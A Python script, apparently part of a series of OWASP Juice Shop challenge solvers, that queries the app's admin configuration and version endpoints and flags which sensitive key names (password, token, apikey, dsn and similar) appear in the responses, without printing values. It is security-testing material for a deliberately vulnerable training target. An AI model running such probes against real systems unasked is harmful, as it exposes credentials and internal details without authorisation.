#!/usr/bin/env python3
"""
juice_challenge_08_excessive_data_exposure.py — excessive data exposure /
sensitive info disclosure.

Juice Shop exposes admin config and version endpoints that leak internal
details (DB driver, framework versions, and — on vulnerable builds — DB
credentials). We request them and report what is disclosed. The returned
secrets are NOT printed in full; we only flag which sensitive keys are present.
Run: python3 juice_challenge_08_excessive_data_exposure.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


SENSITIVE_KEYS = ("password", "pass", "secret", "apikey", "api_key", "token",
                  "dbuser", "db_user", "dsn", "connection")


def scan(obj, found):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if any(s in str(k).lower() for s in SENSITIVE_KEYS):
                found.append(k)
            scan(v, found)
    elif isinstance(obj, list):
        for item in obj:
            scan(item, found)


def main():
    ap = argparse.ArgumentParser(description="Excessive / sensitive data exposure")
    ap.add_argument("--config", default=find_config())
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    hdrs = jc.consumer_headers(808)

    for path in ("/rest/admin/application-configuration", "/rest/admin/application-version"):
        try:
            r = requests.get(f"{base}{path}", headers=hdrs, timeout=tout)
        except requests.RequestException as e:
            print(f"{path:45} -> error: {e}")
            continue
        found = []
        try:
            scan(r.json(), found)
        except ValueError:
            pass
        flagged = sorted(set(found))
        print(f"{path:45} -> HTTP {r.status_code}, sensitive keys: {flagged if flagged else 'none'}")

    print("\nDone — excessive-data-exposure pattern exercised (secret values not printed).")


if __name__ == "__main__":
    main()
